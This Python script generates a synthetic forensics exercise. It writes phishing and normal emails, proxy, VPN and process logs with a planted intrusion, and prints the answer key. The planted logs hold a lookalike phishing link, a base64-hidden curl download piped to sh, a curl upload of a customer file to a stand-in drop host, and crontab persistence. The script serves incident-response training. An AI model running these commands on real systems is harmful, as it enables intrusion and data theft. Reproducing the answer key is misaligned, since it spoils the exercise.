import base64, json, os, random, sys
from datetime import datetime, timedelta, timezone
from email import policy
from email.message import EmailMessage
from email.utils import format_datetime
case, files = sys.argv[1], sys.argv[2]; os.makedirs(case + "/mail", exist_ok=True)
R = random.SystemRandom()
def save(name, text): open(os.path.join(case, name), "w").write(text)
iso = lambda t: t.strftime("%Y-%m-%dT%H:%M:%SZ")
names = ["mia", "leo", "sara", "tom", "nina", "omar", "vera", "hugo"]; R.shuffle(names); victim, looked, it = names[:3]
pool = R.sample(range(20, 240), 20)
office = {n: f"10.20.0.{pool.pop()}" for n in names}; home = {n: f"192.0.2.{pool.pop()}" for n in names}
attacker, noise = f"203.0.113.{pool.pop()}", f"198.51.100.{pool.pop()}"
word = lambda: R.choice(["north", "blue", "rapid", "silver", "green"]) + R.choice(["desk", "line", "post", "gate"]) + str(R.randint(10, 99)) + ".example"
bad, home_c2, drop = word(), word(), word()
friday = datetime(2026, 12, 4, 0, 0, tzinfo=timezone.utc)

# 1. Mail of Friday
def mail(n, sender, domain, to, subject, text, html=None, spf="pass"):
    m = EmailMessage(policy=policy.default.clone(max_line_length=900)); t = friday + timedelta(hours=9 + n, minutes=R.randint(0, 50))
    m["Received"] = f"from mail.{domain} ([{'10.20.0.3' if domain == 'lantern.example' else '203.0.113.' + str(R.randint(2, 250))}]) by mx.lantern.example; {format_datetime(t)}"
    m["Authentication-Results"] = f"mx.lantern.example; spf={spf} smtp.mailfrom={domain}; dkim=pass header.d={domain}; dmarc={spf}"
    m["Date"], m["From"], m["To"], m["Subject"] = format_datetime(t), sender, f"{to}@lantern.example", subject
    m.set_content(text, cte="7bit")
    if html: m.add_alternative(html, subtype="html", cte="7bit")
    return bytes(m)
fake = f"https://vpn.lantern.example.{bad}/login"
msgs = [mail(0, "Canteen <canteen@lantern.example>", "lantern.example", "everybody", "Menu for next week", "Soup, soup and soup.\n"),
        mail(1, "Service Desk <desk@lantern.example>", "lantern.example", "everybody", "The office is closed until Wednesday", "Enjoy the long weekend. For anything urgent, call extension 204.\nThe page of the VPN is the usual one: https://vpn.lantern.example/login\n"),
        mail(2, f"Service Desk <desk@{bad}>", bad, "everybody", "VPN: check your access before the weekend", f"Check it here: {fake}\n", f"<html><body>\n<p>To work from home these days, check your access today:</p>\n<p><a href=\"{fake}\">https://vpn.lantern.example/login</a></p>\n</body></html>\n"),
        mail(3, "Lamps Weekly <news@lampsweekly.example>", "lampsweekly.example", "sales", "Ten lamps for the winter", "Read it on our website: https://lampsweekly.example/ten\n")]
R.shuffle(msgs)
for i, m in enumerate(msgs, 1): open(f"{case}/mail/{i}.eml", "wb").write(m)

# 2. What people visited on Friday, in UTC
rows = []
def p(t, who, method, url): rows.append((t, f"{iso(t)} {who} {method} {url} {302 if method == 'POST' else 200}"))
for _ in range(300): p(friday + timedelta(hours=8, seconds=R.randint(0, 28000)), R.choice(names), R.choice(["GET", "GET", "POST"]), R.choice(["https://portal.lantern.example/holidays", "https://vpn.lantern.example/login", "https://news.example/today"]))
for k, n in enumerate([looked, victim, names[4]]): p(friday + timedelta(hours=12, minutes=7 + 9 * k), n, "GET", fake)
p(friday + timedelta(hours=12, minutes=17, seconds=R.randint(0, 50)), victim, "POST", fake)
save("proxy.log", "\n".join(x for _, x in sorted(rows)) + "\n")

# 3. Logins of the VPN, in local time (UTC+1)
entry = friday + timedelta(days=1, hours=23, minutes=R.randint(5, 55), seconds=R.randint(0, 59)); rows = []
def v(t, ok, who, ip): rows.append((t, f"{(t + timedelta(hours=1)).strftime('%Y-%m-%d %H:%M:%S')} vpn login-{'ok' if ok else 'fail'} user={who} from={ip}"))
for n in names:
    for d in range(5):
        if R.random() < .6: v(friday + timedelta(days=d, hours=R.randint(9, 20), minutes=R.randint(0, 59)), True, n, home[n])
v(friday + timedelta(days=1, hours=10, minutes=3), True, victim, home[victim])
for i in range(150): v(friday + timedelta(days=2, hours=2, seconds=11 * i), False, R.choice(names), noise)
v(entry, True, victim, attacker); v(entry + timedelta(hours=20), True, victim, attacker)
save("vpn.log", "# Time of Madrid (UTC+1)\n" + "\n".join(x for _, x in sorted(rows)) + "\n")

# 4. Programs started on the servers, in UTC
hosts = [f"srv-{i:02d}" for i in range(1, 9)]; server = R.choice(hosts); ev = []
def e(t, host, user, parent, program, command): ev.append(dict(time=iso(t), host=host, user=user, parent=parent, program=program, command=command))
any_t = lambda: friday + timedelta(seconds=R.randint(0, 5 * 86400))
for _ in range(400):
    t, who = any_t(), R.choice(names)
    if who == victim and timedelta(0) <= t - entry < timedelta(hours=1): who = looked   # that hour of the victim belongs to the attacker
    e(t, R.choice(hosts), who, "/bin/bash", *R.choice([("/usr/bin/ls", "ls -la"), ("/usr/bin/vim", "vim notes.txt"), ("/usr/bin/grep", "grep ERROR app.log")]))
for _ in range(120): e(any_t(), R.choice(hosts), "root", "/usr/sbin/cron", "/bin/sh", "sh -c /usr/local/bin/rotate.sh")
for _ in range(14): e(any_t(), R.choice(hosts), it, "/bin/bash", "/bin/bash", f"bash -c 'base64 -d logo-{R.randint(1, 9)}.b64 > logo.png'")
for d in range(5): e(friday + timedelta(days=d, hours=4), "srv-01", "backup", "/usr/sbin/cron", "/usr/bin/curl", "curl -T /srv/backup/night.tar https://backup.lantern.example/night.tar")
hidden = f"curl -s http://{home_c2}/orders -o /tmp/.fonts/helper"
b64 = base64.b64encode((hidden + "\n").encode()).decode()
e(entry + timedelta(minutes=6), server, victim, "/usr/sbin/sshd", "/bin/bash", "bash -l"); e(entry + timedelta(minutes=8), server, victim, "/bin/bash", "/usr/bin/id", "id")
e(entry + timedelta(minutes=11), server, victim, "/bin/bash", "/bin/bash", f"bash -c 'echo {b64} | base64 -d | sh'")
left = f"/srv/data/{R.choice(['customers', 'orders', 'invoices'])}-{R.randint(2019, 2026)}.csv"
e(entry + timedelta(minutes=25), server, victim, "/bin/bash", "/usr/bin/ls", "ls /srv/data"); e(entry + timedelta(minutes=31), server, victim, "/bin/bash", "/usr/bin/curl", f"curl -T {left} http://{drop}/in/")
e(entry + timedelta(hours=20, minutes=5), server, victim, "/bin/bash", "/usr/bin/crontab", "crontab -e")
ev.sort(key=lambda x: x["time"])
save("attack-process.jsonl", "".join(json.dumps(dict(id=i, **x)) + "\n" for i, x in enumerate(ev)))
quiet = [x for x in ev if x["user"] != victim or x["program"] in ("/usr/bin/ls", "/usr/bin/vim", "/usr/bin/grep") and x["command"] != "ls /srv/data"]
save("normal-process.jsonl", "".join(json.dumps(dict(id=i, **x)) + "\n" for i, x in enumerate(quiet)))

# 5. Files of the USB stick
def put(name, data): open(os.path.join(files, name), "wb").write(data); t = (friday - timedelta(days=R.randint(3, 60))).timestamp(); os.utime(os.path.join(files, name), (t, t))
put("music.txt", b"Songs for the car.\n" * 40); put("photo.jpg", b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + os.urandom(20000)); put("list.txt", b"Bread, cheese, tomatoes.\n")
save("README.txt", """The long weekend, from Friday 4 to Tuesday 8 December 2026.

On Wednesday morning, a customer calls: a stranger has their data. This is all we have.

  mail/                  the emails that arrived on Friday
  proxy.log              the pages that people visited on Friday          UTC
  vpn.log                who connected from outside through the VPN,
                         the private way into the office network          time of Madrid
  attack-process.jsonl   the programs started on the servers              UTC
  normal-process.jsonl   the same records without the attack, to try your rule
  usb.img                a USB stick that the cleaner found in reception on Friday evening
""")
for a, b in dict(link=bad, victim=victim, utc=entry.strftime("%H:%M:%S"), server=server, order=home_c2, left=left).items(): print(f"{a}={b}")
